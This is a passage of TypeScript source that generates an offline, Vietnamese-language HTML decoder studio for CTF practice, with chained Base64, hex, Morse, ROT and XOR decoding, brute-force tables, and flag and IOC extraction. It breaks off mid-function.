/**
 * Tool Download & Offline Asset Generator for CyberLab Suite
 * Generates standalone Single-File HTML web applications, CLI Python/Bash scripts,
 * and Forensic Evidence JSON/YAML datasets.
 */

export function triggerFileDownload(
  filename: string,
  content: string,
  mimeType: string = "text/plain;charset=utf-8"
) {
  const blob = new Blob([content], { type: mimeType });
  const url = URL.createObjectURL(blob);
  const a = document.createElement("a");
  a.href = url;
  a.download = filename;
  document.body.appendChild(a);
  a.click();
  document.body.removeChild(a);
  URL.revokeObjectURL(url);
}

// --------------------------------------------------------------------------------------
// 1. DECODER STUDIO (Crypto, Multi-Cipher, Brute-Force & Flag Extractor)
// --------------------------------------------------------------------------------------

export interface DecoderExportOptions {
  defaultDepth?: 1 | 2 | 3;
  op1?: string;
  op2?: string;
  op3?: string;
  xorKey1?: string;
  xorKey2?: string;
  xorKey3?: string;
  rot1?: number;
  rot2?: number;
  rot3?: number;
}

export function generateDecoderOfflineHTML(options: DecoderExportOptions = {}): string {
  const defaultDepth: 1 | 2 | 3 = options.defaultDepth === 2 || options.defaultDepth === 3 ? options.defaultDepth : 1;
  const initConfig = {
    depth: defaultDepth,
    op1: options.op1 || "b64_decode",
    op2: options.op2 || "b64_decode",
    op3: options.op3 || "b64_decode",
    xor1: options.xorKey1 || "0x2e",
    xor2: options.xorKey2 || "0x2e",
    xor3: options.xorKey3 || "0x2e",
    rot1: typeof options.rot1 === "number" ? options.rot1 : 13,
    rot2: typeof options.rot2 === "number" ? options.rot2 : 13,
    rot3: typeof options.rot3 === "number" ? options.rot3 : 13
  };
  const safeInitJson = JSON.stringify(initConfig).replace(/</g, "\\u003c");

  return `<!DOCTYPE html>
<html lang="vi">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>CyberChef Mini & Cryptographic Studio (${defaultDepth} Cấp) - CyberLab Offline</title>
  <style>
    :root {
      --bg: #090d16;
      --card: #0f172a;
      --panel: #020617;
      --border: #1e293b;
      --text: #f8fafc;
      --text-muted: #94a3b8;
      --primary: #10b981;
      --primary-dark: #059669;
      --cyan: #06b6d4;
      --amber: #f59e0b;
      --danger: #ef4444;
    }
    * { box-sizing: border-box; margin: 0; padding: 0; font-family: ui-sans-serif, system-ui, -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; }
    body { background: var(--bg); color: var(--text); padding: 20px; line-height: 1.5; }
    .container { max-width: 1320px; margin: 0 auto; }
    header { display: flex; flex-wrap: wrap; justify-content: space-between; align-items: center; gap: 12px; border-bottom: 1px solid var(--border); padding-bottom: 14px; margin-bottom: 18px; }
    .badge { background: rgba(16, 185, 129, 0.15); color: #34d399; border: 1px solid rgba(16, 185, 129, 0.3); font-size: 11px; padding: 4px 10px; border-radius: 6px; font-weight: 700; font-family: monospace; white-space: nowrap; }
    .samples { display: flex; flex-wrap: wrap; align-items: center; gap: 6px; margin-bottom: 16px; }
    .sample-btn { background: var(--panel); color: #cbd5e1; border: 1px solid var(--border); padding: 5px 10px; border-radius: 6px; font-size: 11px; font-family: ui-monospace, monospace; cursor: pointer; white-space: nowrap; }
    .sample-btn:hover { border-color: #334155; background: #1e293b; color: #fff; }
    .grid { display: grid; grid-template-columns: 1fr 1fr; gap: 18px; }
    @media (max-width: 960px) { .grid { grid-template-columns: 1fr; } }
    .card { background: var(--card); border: 1px solid var(--border); border-radius: 12px; padding: 16px; box-shadow: 0 10px 25px -5px rgba(0,0,0,0.45); display: flex; flex-direction: column; gap: 12px; }
    h2 { font-size: 14px; font-weight: 700; display: flex; justify-content: space-between; align-items: center; gap: 8px; flex-wrap: wrap; }
    .meta-row { font-size: 11px; font-family: ui-monospace, monospace; color: var(--text-muted); display: flex; align-items: center; gap: 8px; }
    textarea { width: 100%; min-height: 128px; background: var(--panel); border: 1px solid var(--border); border-radius: 8px; color: #34d399; padding: 11px; font-family: ui-monospace, monospace; font-size: 12.5px; resize: vertical; outline: none; }
    textarea:focus { border-color: var(--primary); }
    textarea[readonly] { color: #e2e8f0; }
    .depth-bar { display: flex; flex-wrap: wrap; align-items: center; justify-content: space-between; gap: 8px; padding: 8px 10px; background: var(--panel); border: 1px solid var(--border); border-radius: 8px; }
    .depth-group { display: flex; align-items: center; gap: 4px; background: #0f172a; padding: 3px; border-radius: 6px; border: 1px solid var(--border); }
    .depth-btn { border: none; background: transparent; color: var(--text-muted); padding: 5px 11px; border-radius: 5px; font-size: 12px; font-weight: 700; cursor: pointer; white-space: nowrap; }
    .depth-btn:hover { color: #fff; }
    .depth-btn.active-1 { background: var(--primary); color: #fff; }
    .depth-btn.active-2 { background: #0891b2; color: #020617; }
    .depth-btn.active-3 { background: var(--amber); color: #020617; }
    .helper-group { display: flex; align-items: center; gap: 6px; flex-wrap: wrap; }
    .mini-btn { background: #1e293b; color: #cbd5e1; border: 1px solid #334155; padding: 4px 8px; border-radius: 5px; font-size: 11px; font-weight: 600; cursor: pointer; white-space: nowrap; }
    .mini-btn:hover { background: #334155; color: #fff; }
    .level-box { background: rgba(2, 6, 23, 0.72); border: 1px solid var(--border); border-radius: 8px; padding: 10px; display: flex; flex-direction: column; gap: 8px; }
    .level-box.lvl-2 { border-color: rgba(6, 182, 212, 0.38); }
    .level-box.lvl-3 { border-color: rgba(245, 158, 11, 0.42); }
    .level-header { display: flex; justify-content: space-between; align-items: center; font-size: 12px; font-weight: 700; }
    .ops { display: flex; flex-wrap: wrap; gap: 6px; }
    .op-btn { background: #1e293b; color: #cbd5e1; border: 1px solid #334155; padding: 5px 9px; border-radius: 6px; font-size: 11px; font-weight: 600; cursor: pointer; transition: all 0.12s; white-space: nowrap; }
    .op-btn:hover { border-color: #64748b; color: #fff; }
    .op-btn.active-1 { background: var(--primary); color: #fff; border-color: var(--primary); }
    .op-btn.active-2 { background: #0891b2; color: #020617; border-color: #06b6d4; font-weight: 700; }
    .op-btn.active-3 { background: var(--amber); color: #020617; border-color: var(--amber); font-weight: 700; }
    .param-row { display: flex; align-items: center; gap: 8px; font-size: 11px; color: var(--text-muted); padding-top: 4px; }
    .param-input { background: #0f172a; border: 1px solid #334155; color: #fff; border-radius: 5px; padding: 4px 8px; font-family: ui-monospace, monospace; font-size: 12px; width: 140px; outline: none; }
    .stage-box { background: var(--panel); border: 1px solid var(--border); border-radius: 8px; padding: 9px 11px; }
    .stage-box.stage-1 { border-color: rgba(6, 182, 212, 0.35); }
    .stage-box.stage-2 { border-color: rgba(245, 158, 11, 0.4); }
    .stage-head { display: flex; justify-content: space-between; align-items: center; font-size: 11px; color: var(--text-muted); margin-bottom: 5px; }
    .stage-pre { font-family: ui-monospace, monospace; font-size: 12px; color: #67e8f9; white-space: pre-wrap; word-break: break-all; max-height: 82px; overflow-y: auto; }
    .stage-box.stage-2 .stage-pre { color: #fcd34d; }
    .actions { display: flex; flex-wrap: wrap; gap: 8px; }
    .btn { padding: 7px 12px; border-radius: 6px; font-size: 12px; font-weight: 600; cursor: pointer; border: none; display: inline-flex; align-items: center; gap: 6px; white-space: nowrap; }
    .btn-primary { background: var(--primary); color: white; }
    .btn-primary:hover { background: var(--primary-dark); }
    .btn-secondary { background: #334155; color: white; }
    .btn-secondary:hover { background: #475569; }
    .flag-banner { background: rgba(16, 185, 129, 0.1); border: 1px solid rgba(16, 185, 129, 0.4); border-radius: 8px; padding: 10px 14px; display: flex; justify-content: space-between; align-items: center; gap: 10px; }
    .flag-text { color: #34d399; font-family: monospace; font-weight: 700; font-size: 13px; word-break: break-all; }
    .bruteforce-table { width: 100%; border-collapse: collapse; font-size: 11.5px; font-family: monospace; }
    .bruteforce-table th, .bruteforce-table td { padding: 5px 8px; text-align: left; border-bottom: 1px solid var(--border); }
    .bruteforce-table th { background: var(--panel); color: var(--text-muted); position: sticky; top: 0; }
    .toast-bar { position: fixed; right: 18px; bottom: 18px; background: #0f172a; border: 1px solid var(--primary); color: #e2e8f0; padding: 9px 14px; border-radius: 8px; font-size: 12px; font-weight: 600; box-shadow: 0 10px 25px rgba(0,0,0,0.5); opacity: 0; pointer-events: none; transition: opacity 0.2s; z-index: 99; }
    .toast-bar.show { opacity: 1; }
  </style>
</head>
<body>
  <div class="container">
    <header>
      <div>
        <h1 style="font-size: 19px; font-weight: 700;">CyberChef Mini &amp; Cryptographic Engineering Studio</h1>
        <p style="color: var(--text-muted); font-size: 12.5px;">Phiên bản Offline 100% — Hỗ trợ giải mã 1 Cấp, 2 Cấp, 3 Cấp lồng nhau &amp; Dò khóa Caesar/XOR</p>
      </div>
      <div class="badge" id="headerBadge">OFFLINE PRO v4.5 · ${defaultDepth} CẤP</div>
    </header>

    <div class="samples">
      <span style="font-size: 11px; color: var(--amber); font-weight: 700; text-transform: uppercase;">Mẫu CTF:</span>
      <button class="sample-btn" onclick="applyPreset('b64_1')">1 Cấp (Base64)</button>
      <button class="sample-btn" onclick="applyPreset('hex_1')">1 Cấp (ICMP Hex)</button>
      <button class="sample-btn" onclick="applyPreset('b64_2')">2 Cấp (B64 → B64)</button>
      <button class="sample-btn" onclick="applyPreset('b64_hex_2')">2 Cấp (B64 → Hex)</button>
      <button class="sample-btn" onclick="applyPreset('b64_3')">3 Cấp (B64 ×3)</button>
      <button class="sample-btn" onclick="applyPreset('b64_hex_b64_3')">3 Cấp (B64→Hex→B64)</button>
      <button class="sample-btn" onclick="applyPreset('morse_1')">Morse Code</button>
      <button class="sample-btn" onclick="applyPreset('rot_1')">ROT-13</button>
      <button class="sample-btn" onclick="clearInput()">Xóa</button>
    </div>

    <div class="grid">
      <!-- Left: Input & 1/2/3 Level Config -->
      <div class="card">
        <h2>
          <span>Dữ Liệu Đầu Vào (Ciphertext / Input)</span>
          <span class="meta-row">
            <span id="inputLength">0 ký tự</span>
            <span>·</span>
            <span id="inputEntropy">0.000 H</span>
          </span>
        </h2>

        <textarea id="inputText" placeholder="Dán chuỗi Base64, Base32, Hex, Morse, Binary, XOR hoặc URL cần giải mã...">Q3liZXJBcmVuYXtsZXRzX2hhY2tfdGhlX3BsYW5ldF8yMDI2fQ==</textarea>

        <div class="depth-bar">
          <div style="display: flex; align-items: center; gap: 8px; flex-wrap: wrap;">
            <span style="font-size: 12px; color: var(--text-muted); font-weight: 600;">Chế độ giải mã:</span>
            <div class="depth-group">
              <button type="button" class="depth-btn" id="btnDepth1" onclick="setDepth(1)">1 Cấp</button>
              <button type="button" class="depth-btn" id="btnDepth2" onclick="setDepth(2)">2 Cấp</button>
              <button type="button" class="depth-btn" id="btnDepth3" onclick="setDepth(3)">3 Cấp</button>
            </div>
          </div>
          <div class="helper-group" id="depthHelpers" style="display: none;">
            <button type="button" class="mini-btn" id="btnSyncAll" onclick="syncAllFromLevel1()">×2 Giống Cấp 1</button>
            <button type="button" class="mini-btn" onclick="swapLevels(1, 2)">Đổi 1 ↔ 2</button>
            <button type="button" class="mini-btn" id="btnSwap23" style="display: none;" onclick="swapLevels(2, 3)">Đổi 2 ↔ 3</button>
          </div>
        </div>

        <!-- Level 1 -->
        <div class="level-box">
          <div class="level-header">
            <span style="color: #e2e8f0;">Cấp 1 (Lần giải mã 1):</span>
            <span style="color: #34d399; font-family: monospace; font-size: 11px;">Đầu vào → Cấp 1</span>
          </div>
          <div class="ops" id="opsLevel1"></div>
          <div class="param-row" id="paramLevel1" style="display: none;"></div>
        </div>

        <!-- Level 2 -->
        <div class="level-box lvl-2" id="boxLevel2" style="display: none;">
          <div class="level-header">
            <span style="color: #67e8f9;">Cấp 2 (Giải mã tiếp từ kết quả Cấp 1):</span>
            <span style="color: #67e8f9; font-family: monospace; font-size: 11px;">Cấp 1 → Cấp 2</span>
          </div>
          <div class="ops" id="opsLevel2"></div>
          <div class="param-row" id="paramLevel2" style="display: none;"></div>
        </div>

        <!-- Level 3 -->
        <div class="level-box lvl-3" id="boxLevel3" style="display: none;">
          <div class="level-header">
            <span style="color: #fcd34d;">Cấp 3 (Giải mã tiếp từ kết quả Cấp 2):</span>
            <span style="color: #fcd34d; font-family: monospace; font-size: 11px;">Cấp 2 → Cấp 3</span>
          </div>
          <div class="ops" id="opsLevel3"></div>
          <div class="param-row" id="paramLevel3" style="display: none;"></div>
        </div>
      </div>

      <!-- Right: Intermediate Stages + Final Output + Bruteforce -->
      <div class="card">
        <h2>
          <span id="outputTitle" style="color: #34d399;">KẾT QUẢ CẤP 1 (FINAL OUTPUT)</span>
          <span class="meta-row">
            <span id="outputLength">0 ký tự</span>
            <span>·</span>
            <span id="outputEntropy">0.000 H</span>
          </span>
        </h2>

        <div class="stage-box stage-1" id="stage1Preview" style="display: none;">
          <div class="stage-head">
            <span id="stage1Label">Kết quả trung gian Cấp 1</span>
            <button type="button" class="mini-btn" onclick="copyTextValue(state.stage1, 'Cấp 1')">Chép Cấp 1</button>
          </div>
          <div class="stage-pre" id="stage1Text"></div>
        </div>

        <div class="stage-box stage-2" id="stage2Preview" style="display: none;">
          <div class="stage-head">
            <span id="stage2Label">Kết quả trung gian Cấp 2</span>
            <button type="button" class="mini-btn" onclick="copyTextValue(state.stage2, 'Cấp 2')">Chép Cấp 2</button>
          </div>
          <div class="stage-pre" id="stage2Text"></div>
        </div>

        <textarea id="outputText" readonly placeholder="Kết quả giải mã sẽ hiển thị tại đây..."></textarea>

        <div class="actions">
          <button class="btn btn-primary" onclick="copyTextValue(output.value, 'Kết quả cuối')">Sao Chép Kết Quả</button>
          <button class="btn btn-secondary" onclick="swapInputOutput()">Đảo Đầu Vào</button>
          <button class="btn btn-secondary" onclick="saveToFile()">Lưu File .txt</button>
        </div>

        <div id="flagContainer" style="display: none;" class="flag-banner">
          <div>
            <div style="font-size: 10.5px; text-transform: uppercase; color: #a7f3d0; font-weight: 700;">Phát hiện Flag An Ninh Mạng!</div>
            <div id="flagValue" class="flag-text">CyberArena{...}</div>
          </div>
          <button class="btn btn-primary" onclick="copyTextValue(flagValue.innerText, 'Flag')">Sao Chép Cờ</button>
        </div>

        <div style="margin-top: 6px; border-top: 1px solid var(--border); padding-top: 12px;">
          <div style="display: flex; justify-content: space-between; align-items: center; gap: 8px; flex-wrap: wrap; margin-bottom: 8px;">
            <span style="font-size: 12px; font-weight: 700; color: var(--text-muted);">DÒ QUÉT VÉT CẠN (CAESAR ROT 1–25 / XOR 1-BYTE):</span>
            <div style="display: flex; gap: 6px;">
              <button class="mini-btn" onclick="runCaesarBruteforce()">Quét 25 ROT</button>
              <button class="mini-btn" onclick="runXorBruteforce()">Quét 256 XOR</button>
            </div>
          </div>
          <div style="max-height: 180px; overflow-y: auto; border: 1px solid var(--border); border-radius: 6px;">
            <table class="bruteforce-table" id="bruteTable">
              <thead><tr><th style="width: 90px;">Khóa</th><th>Bản dịch</th></tr></thead>
              <tbody><tr><td colspan="2" style="color: #64748b;">Nhấn nút để quét từ dữ liệu đầu vào</td></tr></tbody>
            </table>
          </div>
        </div>
      </div>
    </div>
  </div>

  <div class="toast-bar" id="toastBar"></div>

  <script>
    const INIT_CFG = ${safeInitJson};
    const OPS = [
      { id: "b64_decode", label: "Base64 Dec" },
      { id: "b64_encode", label: "Base64 Enc" },
      { id: "b32_decode", label: "Base32 Dec" },
      { id: "b32_encode", label: "Base32 Enc" },
      { id: "hex_decode", label: "Hex to Text" },
      { id: "hex_encode", label: "Text to Hex" },
      { id: "binary_decode", label: "Binary to Text" },
      { id: "binary_encode", label: "Text to Binary" },
      { id: "morse_decode", label: "Morse Dec" },
      { id: "morse_encode", label: "Morse Enc" },
      { id: "rot_n", label: "Caesar ROT-N" },
      { id: "atbash", label: "Atbash Cipher" },
      { id: "xor_single", label: "XOR Single" },
      { id: "xor_multi", label: "XOR Multi" },
      { id: "url_decode", label: "URL Decode" },
      { id: "url_encode", label: "URL Encode" },
      { id: "defang", label: "Defang IOC" },
      { id: "refang", label: "Refang IOC" },
      { id: "extract_flags", label: "Trích Flag" },
      { id: "extract_ips", label: "Trích IPv4" },
      { id: "extract_hashes", label: "Trích Hash" },
      { id: "reverse", label: "Đảo Chuỗi" }
    ];

    const B32_ALPHA = "ABCDEFGHIJKLMNOPQRSTUVWXYZ234567";
    const morseMap = { A: ".-", B: "-...", C: "-.-.", D: "-..", E: ".", F: "..-.", G: "--.", H: "....", I: "..", J: ".---", K: "-.-", L: ".-..", M: "--", N: "-.", O: "---", P: ".--.", Q: "--.-", R: ".-.", S: "...", T: "-", U: "..-", V: "...-", W: ".--", X: "-..-", Y: "-.--", Z: "--..", "0": "-----", "1": ".----", "2": "..---", "3": "...--", "4": "....-", "5": ".....", "6": "-....", "7": "--...", "8": "---..", "9": "----.", ".": ".-.-.-", ",": "--..--", "?": "..--..", "/": "-..-.", "-": "-....-", "(": "-.--.", ")": "-.--.-", " ": "/" };
    const revMorse = Object.entries(morseMap).reduce((acc, [c, m]) => ({ ...acc, [m]: c }), {});

    const state = {
      depth: INIT_CFG.depth || 1,
      op1: INIT_CFG.op1 || "b64_decode",
      op2: INIT_CFG.op2 || "b64_decode",
      op3: INIT_CFG.op3 || "b64_decode",
      xor1: INIT_CFG.xor1 || "0x2e",
      xor2: INIT_CFG.xor2 || "0x2e",
      xor3: INIT_CFG.xor3 || "0x2e",
      rot1: Number(INIT_CFG.rot1 || 13),
      rot2: Number(INIT_CFG.rot2 || 13),
      rot3: Number(INIT_CFG.rot3 || 13),
      stage1: "",
      stage2: "",
      finalOut: ""
    };

    const input = document.getElementById('inputText');
    const output = document.getElementById('outputText');
    const flagContainer = document.getElementById('flagContainer');
    const flagValue = document.getElementById('flagValue');

    function showToast(msg) {
      const bar = document.getElementById('toastBar');
      bar.innerText = msg;
      bar.classList.add('show');
      setTimeout(() => bar.classList.remove('show'), 2200);
    }

    function calcEntropy(str) {
      if (!str) return "0.000";
      const freq = {};
      for (let i = 0; i < str.length; i++) freq[str[i]] = (freq[str[i]] || 0) + 1;
      let ent = 0;
      for (const k in freq) {
        const p = freq[k] / str.length;
        ent -= p * Math.log2(p);
      }
      return ent.toFixed(3);
    }

    function base32Encode(str) {
      const bytes = new TextEncoder().encode(str);
      let bits = 0, val = 0, out = "";
      for (let i = 0; i < bytes.length; i++) {
        val = (val << 8) | bytes[i];
        bits += 8;
        while (bits >= 5) { out += B32_ALPHA[(val >>> (bits - 5)) & 31]; bits -= 5; }
      }
      if (bits > 0) out += B32_ALPHA[(val << (5 - bits)) & 31];
      while (out.length % 8 !== 0) out += "=";
      return out;
    }

    function base32Decode(str) {
      const clean = str.toUpperCase().replace(/=+$/, "");
      let bits = 0, val = 0, bytes = [];
      for (let i = 0; i < clean.length; i++) {
        const idx = B32_ALPHA.indexOf(clean[i]);
        if (idx === -1) continue;
        val = (val << 5) | idx;
        bits += 5;
        if (bits >= 8) { bytes.push((val >>> (bits - 8)) & 255); bits -= 8; }
      }
      return new TextDecoder().decode(new Uint8Array(bytes));
    }

    function applyOperation(data, op, rotVal, xorVal) {
      if (!data) return "";
      try {
        switch (op) {
          case "b64_decode": return atob(data.trim().replace(/\\s/g, ""));
          case "b64_encode": return btoa(data);
          case "b32_decode": return base32Decode(data);
          case "b32_encode": return base32Encode(data);
          case "hex_decode": {
            const clean = data.replace(/[^0-9a-fA-F]/g, "");
            let str = "";
            for (let i = 0; i < clean.length; i += 2) str += String.fromCharCode(parseInt(clean.substring(i, i + 2), 16));
            return str;
          }
          case "hex_encode": return data.split("").map(c => c.charCodeAt(0).toString(16).padStart(2, "0")).join(" ");
          case "binary_decode": return data.trim().split(/\\s+/).map(b => String.fromCharCode(parseInt(b, 2))).join("");
          case "binary_encode": return data.split("").map(c => c.charCodeAt(0).toString(2).padStart(8, "0")).join(" ");
          case "morse_decode": return data.trim().split(" ").map(w => w === "/" ? " " : (revMorse[w] || "?")).join("");
          case "morse_encode": return data.toUpperCase().split("").map(c => morseMap[c] || c).join(" ");
          case "rot_n": {
            const shift = ((Number(rotVal) || 13) % 26 + 26) % 26;
            return data.replace(/[a-zA-Z]/g, c => {
              const code = c.charCodeAt(0);
              const base = code >= 65 && code <= 90 ? 65 : 97;
              return String.fromCharCode(((code - base - shift + 26) % 26) + base);
            });
          }
          case "atbash": return data.replace(/[a-zA-Z]/g, c => {
            const code = c.charCodeAt(0);
            const base = code >= 65 && code <= 90 ? 65 : 97;
            return String.fromCharCode(base + (25 - (code - base)));
          });
          case "xor_single": {
            const rawK = String(xorVal || "0x2e").trim();
            const k = rawK.startsWith("0x") ? parseInt(rawK, 16) : (parseInt(rawK, 10) || rawK.charCodeAt(0) || 0);
            return data.split("").map(c => String.fromCharCode(c.charCodeAt(0) ^ k)).join("");
          }
          case "xor_multi": {
            const keyStr = String(xorVal || "KEY");
            let out = "";
            for (let i = 0; i < data.length; i++) out += String.fromCharCode(data.charCodeAt(i) ^ keyStr.charCodeAt(i % keyStr.length));
            return out;
          }
          case "url_decode": return decodeURIComponent(data);
          case "url_encode": return encodeURIComponent(data);
          case "defang": return data.replace(/https?:\\/\\//gi, m => m.replace("http", "hxxp")).replace(/\\./g, "[.]");
          case "refang": return data.replace(/hxxps?:\\/\\//gi, m => m.replace("hxxp", "http")).replace(/\\[\\.\\]/g, ".");
          case "extract_flags": {
            const m = data.match(/(CyberArena|FLAG|CTF)\\{[^}]+\\}/gi);
            return m ? m.join("\\n") : "[Không tìm thấy mẫu Flag]";
          }
          case "extract_ips": {
            const m = data.match(/\\b(?:\\d{1,3}\\.){3}\\d{1,3}\\b/g);
            return m ? Array.from(new Set(m)).join("\\n") : "[Không tìm thấy IPv4]";
          }
          case "extract_hashes": {
            const m = data.match(/\\b[0-9a-fA-F]{32,64}\\b/g);
            return m ? Array.from(new Set(m)).join("\\n") : "[Không tìm thấy Hash]";
          }
          case "reverse": return data.split("").reverse().join("");
          default: return data;
        }
      } catch (err) {
        return "[Lỗi giải mã]: " + err.message;
      }
    }

    function opLabel(id, rot) {
      if (id === "rot_n") return "ROT-" + rot;
      const found = OPS.find(o => o.id === id);
      return found ? found.label : id;
    }

    function renderLevelControls(level) {
      const container = document.getElementById("opsLevel" + level);
      const paramBox = document.getElementById("paramLevel" + level);
      const activeOp = state["op" + level];
      const activeRot = state["rot" + level];
      const activeXor = state["xor" + level];

      container.innerHTML = OPS.map(op => {
        const isAct = activeOp === op.id;
        const cls = isAct ? "op-btn active-" + level : "op-btn";
        const lbl = op.id === "rot_n" ? "ROT-" + activeRot : op.label;
        return '<button type="button" class="' + cls + '" onclick="selectOp(' + level + ', \\'' + op.id + '\\')">' + lbl + '</button>';
      }).join("");

      if (activeOp === "rot_n") {
        paramBox.style.display = "flex";
        paramBox.innerHTML = '<span>Độ dịch ROT Cấp ' + level + ':</span><input class="param-input" type="number" min="1" max="25" value="' + activeRot + '" oninput="setParam(' + level + ', \\'rot\\', this.value)" />';
      } else if (activeOp === "xor_single" || activeOp === "xor_multi") {
        paramBox.style.display = "flex";
        paramBox.innerHTML = '<span>Khóa XOR Cấp ' + level + ':</span><input class="param-input" type="text" value="' + activeXor.replace(/"/g, "&quot;") + '" oninput="setParam(' + level + ', \\'xor\\', this.value)" />';
      } else {
        paramBox.style.display = "none";
        paramBox.innerHTML = "";
      }
    }

    function selectOp(level, opId) {
      state["op" + level] = opId;
      renderAll();
    }

    function setParam(level, kind, val) {
      if (kind === "rot") state["rot" + level] = Number(val) || 13;
      if (kind === "xor") state["xor" + level] = val;
      recomputeOnly();
    }

    function setDepth(d) {
      if (state.depth === 1 && d > 1) {
        state.op2 = state.op1;
        state.xor2 = state.xor1;
        state.rot2 = state.rot1;
        if (d === 3) {
          state.op3 = state.op1;
          state.xor3 = state.xor1;
          state.rot3 = state.rot1;
        }
      }
      state.depth = d;
      renderAll();
    }

    function syncAllFromLevel1() {
      state.op2 = state.op1;
      state.xor2 = state.xor1;
      state.rot2 = state.rot1;
      if (state.depth === 3) {
        state.op3 = state.op1;
        state.xor3 = state.xor1;
        state.rot3 = state.rot1;
      }
      renderAll();
      showToast("Đã đồng bộ thuật toán Cấp 1 cho cả " + state.depth + " cấp");
    }

    function swapLevels(a, b) {
      const tmpOp = state["op" + a], tmpX = state["xor" + a], tmpR = state["rot" + a];
      state["op" + a] = state["op" + b]; state["xor" + a] = state["xor" + b]; state["rot" + a] = state["rot" + b];
      state["op" + b] = tmpOp; state["xor" + b] = tmpX; state["rot" + b] = tmpR;
      renderAll();
    }

    function recomputeOnly() {
      const val = input.value;
      document.getElementById("inputLength").innerText = val.length + " ký tự";
      document.getElementById("inputEntropy").innerText = calcEntropy(val) + " H";

      const s1 = applyOperation(val, state.op1, state.rot1, state.xor1);
      const s2 = state.depth >= 2 ? applyOperation(s1, state.op2, state.rot2, state.xor2) : "";
      const s3 = state.depth === 3 ? applyOperation(s2, state.op3, state.rot3, state.xor3) : "";

      state.stage1 = s1;
      state.stage2 = s2;
      state.finalOut = state.depth === 3 ? s3 : state.depth === 2 ? s2 : s1;

      output.value = state.finalOut;
      document.getElementById("outputLength").innerText = state.finalOut.length + " ký tự";
      document.getElementById("outputEntropy").innerText = calcEntropy(state.finalOut) + " H";

      const st1Box = document.getElementById("stage1Preview");
      const st2Box = document.getElementById("stage2Preview");
      if (state.depth >= 2) {
        st1Box.style.display = "block";
        document.getElementById("stage1Label").innerText = "Kết quả trung gian Cấp 1 (" + opLabel(state.op1, state.rot1) + " → " + opLabel(state.op2, state.rot2) + (state.depth === 3 ? " → " + opLabel(state.op3, state.rot3) : "") + "):";
        document.getElementById("stage1Text").innerText = s1 || "(trống)";
      } else {
        st1Box.style.display = "none";
      }

      if (state.depth === 3) {
        st2Box.style.display = "block";
        document.getElementById("stage2Label").innerText = "Kết quả trung gian Cấp 2 (" + opLabel(state.op2, state.rot2) + " → " + opLabel(state.op3, state.rot3) + "):";
        document.getElementById("stage2Text").innerText = s2 || "(trống)";
      } else {
        st2Box.style.display = "none";
      }

      const match = state.finalOut.match(/(CyberArena|FLAG|CTF)\\{.*?\\}/i);
      if (match) {
        flagContainer.style.display = "flex";
        flagValue.innerText = match[0];
      } else {
        flagContainer.style.display = "none";
      }
    }

    function renderAll() {
      document.getElementById("headerBadge").innerText = "OFFLINE PRO v4.5 · " + state.depth + " CẤP";
      document.getElementById("btnDepth1").className = "depth-btn" + (state.depth === 1 ? " active-1" : "");
      document.getElementById("btnDepth2").className = "depth-btn" + (state.depth === 2 ? " active-2" : "");
      document.getElementById("btnDepth3").className = "depth-btn" + (state.depth === 3 ? " active-3" : "");

      document.getElementById("depthHelpers").style.display = state.depth >= 2 ? "flex" : "none";
      document.getElementById("btnSyncAll").innerText = "×" + state.depth + " Giống Cấp 1";
      document.getElementById("btnSwap23").style.display = state.depth === 3 ? "inline-block" : "none";

      document.getElementById("boxLevel2").style.display = state.depth >= 2 ? "flex" : "none";
      document.getElementById("boxLevel3").style.display = state.depth === 3 ? "flex" : "none";

      document.getElementById("outputTitle").innerText = "KẾT QUẢ CẤP " + state.depth + " (FINAL OUTPUT)";

      renderLevelControls(1);
      if (state.depth >= 2) renderLevelControls(2);
      if (state.depth === 3) renderLevelControls(3);
      recomputeOnly();
    }

    function applyPreset(name) {
      if (name === "b64_1") {
        input.value = "Q3liZXJBcmVuYXtsZXRzX2hhY2tfdGhlX3BsYW5ldF8yMDI2fQ==";
        state.depth = 1; state.op1 = "b64_decode";
      } else if (name === "hex_1") {
        input.value = "43796265724172656e617b564c414e5f39395f49434d505f54756e6e656c5f457866696c74726174696f6e5f323032367d";
        state.depth = 1; state.op1 = "hex_decode";
      } else if (name === "b64_2") {
        input.value = "UTNsaVpYSkJjbVZ1WVh0a2IzVmliR1ZmWkdWamIyUmxYekl3TWpaOQ==";
        state.depth = 2; state.op1 = "b64_decode"; state.op2 = "b64_decode";
      } else if (name === "b64_hex_2") {
        input.value = "NDM3OTYyNjU3MjQxNzI2NTZlNjE3YjY0NmY3NTYyNmM2NTVmNjQ2NTYzNmY2NDY1NWYzMjMwMzIzNjdk";
        state.depth = 2; state.op1 = "b64_decode"; state.op2 = "hex_decode";
      } else if (name === "b64_3") {
        input.value = "VVROc2FWcFlTa0pqYlZaMVdWaDBNR050YkhkaVIxWm1Xa2RXYW1JeVVteFlla2wzVFdwYU9RPT0=";
        state.depth = 3; state.op1 = "b64_decode"; state.op2 = "b64_decode"; state.op3 = "b64_decode";
      } else if (name === "b64_hex_b64_3") {
        input.value = "NTEzMzZjNjk1YTU4NGE0MjYzNmQ1Njc1NTk1ODc0MzA2MzZkNmM3NzYyNDc1NjY2NWE0NzU2NmE2MjMyNTI2YzU4N2E0OTc3NGQ2YTVhMzk=";
        state.depth = 3; state.op1 = "b64_decode"; state.op2 = "hex_decode"; state.op3 = "b64_decode";
      } else if (name === "morse_1") {
        input.value = "-.-. -.-- -... . .-. .- .-. . -. .- / -- --- .-. ... .";
        state.depth = 1; state.op1 = "morse_decode";
      } else if (name === "rot_1") {
        input.value = "PloreNeran{ebg13_punyyratr_fbyirq}";
        state.depth = 1; state.op1 = "rot_n"; state.rot1 = 13;
      }
      renderAll();
    }

    function clearInput() {
      input.value = "";
      recomputeOnly();
    }

    function copyTextValue(val, label) {
      if (!val) return;
      navigator.clipboard.writeText(val);
      showToast("Đã sao chép " + label + "!");
    }

    function swapInputOutput() {
      if (!state.finalOut) return;
      input.value = state.finalOut;
      recomputeOnly();
    }

    function saveToFile() {
      const blob = new Blob([state.finalOut], { type: "text/plain;charset=utf-8" });
      const a = document.createElement("a");
      a.href = URL.createObjectURL(blob);
      a.download = "cyberlab_decoded_" + state.depth + "cap_" + Date.now() + ".txt";
      a.click();
    }

    function runCaesarBruteforce() {
      const val = input.value;
      if (!val) return;
      const tbody = document.querySelector("#bruteTable tbody");
      tbody.innerHTML = "";
      for (let shift = 1; shift <= 25; shift++) {
        const decoded = applyOperation(val, "rot_n", shift, "");
        const tr = document.createElement("tr");
